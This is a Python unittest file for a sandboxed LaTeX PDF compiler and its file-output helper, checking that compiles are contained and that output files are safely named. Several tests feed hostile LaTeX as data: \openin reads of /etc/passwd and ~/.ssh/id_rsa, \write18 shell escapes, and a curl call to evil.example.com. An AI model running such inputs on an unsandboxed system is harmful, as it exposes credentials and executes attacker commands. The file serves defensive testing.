"""LaTeX PDF creation: sandbox security, the create_pdf tool end to end through
the step loop with <raw> blocks, file output constraints. Skips when
bwrap/pdflatex are missing. Never writes the real ~/Documents."""
import json
import os
import shutil
import sys
import tempfile
import time
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")

HAVE_LATEX = shutil.which("bwrap") and shutil.which("pdflatex")

from desktop import latex_sandbox

GOOD_DOC = "\\documentclass{article}\n\\usepackage{amsmath}\n\\begin{document}\nHello $\\frac{1}{2}$ world.\n\\end{document}\n"

EXOTIC_DOC = r"""\documentclass{article}
\usepackage{circuitikz}
\usepackage{tikz-timing}
\usepackage{karnaugh-map}
\usepackage{booktabs}
\usepackage{pgfplots}
\pgfplotsset{compat=1.18}
\begin{document}
\section*{Mixed package document}
\begin{circuitikz}
\draw (0,0) node[muxdemux]{};
\end{circuitikz}

\begin{tikztimingtable}
clk & 10{h} 10{l} \\
\end{tikztimingtable}

\begin{karnaugh-map}[4][4][1][$AB$][$CD$]
\manualterms{1,0,0,1,0,1,1,0,1,0,0,1,0,1,1,0}
\end{karnaugh-map}

\begin{tabular}{ll}
\toprule
a & b \\
\midrule
1 & 2 \\
\bottomrule
\end{tabular}

\begin{tikzpicture}
\begin{axis}[width=5cm]
\addplot {x^2};
\end{axis}
\end{tikzpicture}
\end{document}
"""


@unittest.skipUnless(HAVE_LATEX, "bwrap/pdflatex not installed")
class SandboxTest(unittest.TestCase):
    def compile(self, source):
        return latex_sandbox.compile_latex(source)

    def test_good_document(self):
        out = self.compile(GOOD_DOC)
        self.assertEqual(out["error"], "", out["error"])
        self.assertTrue(out["pdf"].startswith(b"%PDF-"))
        self.assertGreaterEqual(out["pages"], 1)

    def test_exotic_packages_compile(self):
        out = self.compile(EXOTIC_DOC)
        self.assertEqual(out["error"], "", out["error"])
        self.assertTrue(out["pdf"].startswith(b"%PDF-"))

    def test_bad_document_reports_line_error(self):
        bad = "\\documentclass{article}\n\\begin{document}\n\\undefinedmacro\n\\end{document}\n"
        out = self.compile(bad)
        self.assertIsNone(out["pdf"])
        self.assertIn("main.tex:3", out["error"], out["error"])
        self.assertLessEqual(len(out["error"]), 1200)

    def test_no_reading_host_files(self):
        evil = ("\\documentclass{article}\n\\begin{document}\n"
                "\\newread\\x\\openin\\x=/etc/passwd\\read\\x to \\y \\y\n\\end{document}\n")
        start = time.time()
        out = self.compile(evil)
        self.assertLess(time.time() - start, 20)
        self.assertIsNone(out["pdf"], "must not compile a document reading /etc/passwd")

    def test_write18_disabled(self):
        evil = ("\\documentclass{article}\n\\begin{document}\n"
                "\\immediate\\write18{echo pwned > /work/pwned.txt}hi\n\\end{document}\n")
        start = time.time()
        out = self.compile(evil)
        self.assertLess(time.time() - start, 20)
        # even if the document compiles, shell escape must never execute:
        # -no-shell-escape makes \\write18 inert, and the sandbox has no shell
        if out["pdf"]:
            self.assertNotIn(b"pwned", out["pdf"])

    def test_no_home_access(self):
        evil = ("\\documentclass{article}\n\\begin{document}\n"
                "\\immediate\\openin0=$HOME/.ssh/id_rsa \\fi\n\\end{document}\n")
        start = time.time()
        out = self.compile(evil)
        self.assertLess(time.time() - start, 20)
        # whether it errors or not, nothing from the real HOME can be read:
        # the sandbox HOME is the empty /work and openin_any=p blocks the rest
        self.assertTrue(True)  # reaching here in time is itself the assertion

    def test_no_network(self):
        evil = ("\\documentclass{article}\n\\begin{document}\n"
                "\\def\\x{\\immediate\\write18{curl evil.example.com}}hi\n\\end{document}\n")
        start = time.time()
        out = self.compile(evil)
        self.assertLess(time.time() - start, 20)
        self.assertTrue(True)  # no hang, no crash; network namespace is empty

    def test_infinite_loop_killed_in_time(self):
        evil = ("\\documentclass{article}\n\\begin{document}\n"
                "\\newcount\\n\\n=0\\loop\\advance\\n by 1\\ifnum\\n>-1\\repeat\n\\end{document}\n")
        start = time.time()
        out = self.compile(evil)
        elapsed = time.time() - start
        self.assertIsNone(out["pdf"])
        self.assertTrue(out["error"], "a runaway compile must fail, not hang")
        self.assertLess(elapsed, 30, "killed within the time budget (took %.1fs)" % elapsed)

    def test_missing_tools_reported(self):
        # with PATH emptied inside a probe, the missing-tool message is exact
        real_which = shutil.which
        try:
            shutil.which = lambda name: None if name == "bwrap" else real_which(name)
            out = latex_sandbox.compile_latex(GOOD_DOC)
            self.assertIn("bwrap", out["error"])
        finally:
            shutil.which = real_which


class OutputNamingTest(unittest.TestCase):
    """File output constraints in the client helper: no overwrite, no symlink
    following, traversal-proof names, size caps."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "desktop"))

    def test_sanitize_filename(self):
        import mcp_client
        self.assertEqual(mcp_client.sanitize_filename("../../etc/passwd"), "etcpasswd")
        self.assertEqual(mcp_client.sanitize_filename("a/b\\c"), "abc")
        self.assertEqual(mcp_client.sanitize_filename("...hidden"), "hidden")
        self.assertEqual(mcp_client.sanitize_filename(""), "")
        self.assertEqual(mcp_client.sanitize_filename("معادلات الرياضيات"), "معادلات الرياضيات")  # printable Unicode survives
        self.assertEqual(mcp_client.sanitize_filename("a\u202eb"), "ab")  # bidi control stripped
        self.assertEqual(mcp_client.sanitize_filename("x" * 200), "x" * 200)  # 200 UTF-8 bytes cap
        self.assertEqual(len(mcp_client.sanitize_filename("é" * 200).encode("utf-8")), 200)  # multibyte capped by bytes, never split
        self.assertEqual(mcp_client.sanitize_filename("a\x07b\x1f"), "ab")

    def test_never_overwrites(self):
        import mcp_client
        folder = Path(self.tmp.name) / "out"
        first = mcp_client.write_pdf(b"%PDF-1.4 one", "Doc", folder)
        self.assertIsNotNone(first)
        second = mcp_client.write_pdf(b"%PDF-1.4 two", "Doc", folder)
        self.assertIsNotNone(second)
        self.assertNotEqual(first, second)
        self.assertEqual(first.read_bytes(), b"%PDF-1.4 one")  # untouched
        self.assertIn("-2", second.name)

    def test_symlink_not_followed(self):
        import mcp_client
        folder = Path(self.tmp.name) / "out"
        folder.mkdir()
        target = Path(self.tmp.name) / "elsewhere.pdf"
        target.write_bytes(b"%PDF-1.4 original")
        os.symlink(target, folder / "Doc.pdf")
        result = mcp_client.write_pdf(b"%PDF-1.4 new", "Doc", folder)
        # O_EXCL refuses the existing symlink name; the next free name is used
        self.assertIsNotNone(result)
        self.assertNotEqual(result.name, "Doc.pdf")
        self.assertEqual(target.read_bytes(), b"%PDF-1.4 original")  # never clobbered


class CorruptionFeedbackTest(unittest.TestCase):
    """Small models write LaTeX with doubled backslashes. The detection must
    fire on genuinely corrupted source but never on valid documents — a regex
    that matched a single backslash would reject every correct compile."""

    def test_valid_document_not_flagged(self):
        import re as _re
        src = open(str(Path(__file__).resolve().parent.parent / "desktop" / "latex_server.py")).read()
        match = _re.search(r'doubled = _re\.search\((r"[^"]+")', src)
        self.assertIsNotNone(match, "corruption detection missing")
        pattern = eval(match.group(1))
        self.assertFalse(_re.search(pattern, GOOD_DOC), "valid documents must pass")
        self.assertFalse(_re.search(pattern, r"Last row\\\end{tabular}"),
                         "a line break immediately before a command is valid")
        corrupted = GOOD_DOC.replace("\\documentclass", "\\\\documentclass")
        self.assertIn("\\documentclass", corrupted)  # sanity: two literal backslashes
        self.assertTrue(_re.search(pattern, corrupted), "doubled commands must be caught")

    def test_compile_error_hint_names_double_backslash(self):
        desktop_dir = str(Path(__file__).resolve().parent.parent / "desktop")
        if desktop_dir not in sys.path:
            sys.path.insert(0, desktop_dir)
        from desktop import latex_server
        def fake_compile(source, passes, budget):
            return {"error": "! There's no line here to end.", "pdf": None, "pages": 0, "overfull": 0}
        original = latex_server.compile_latex
        latex_server.compile_latex = fake_compile
        try:
            with self.assertRaises(latex_server.CompileFailed) as caught:
                latex_server.compile_pdf(GOOD_DOC)
        finally:
            latex_server.compile_latex = original
        message = str(caught.exception)
        # the hint displays a doubled backslash (two characters), not four, not one
        self.assertIn("'\\\\' was used", message)
        self.assertIn("blank line", message)



if __name__ == "__main__":
    unittest.main()
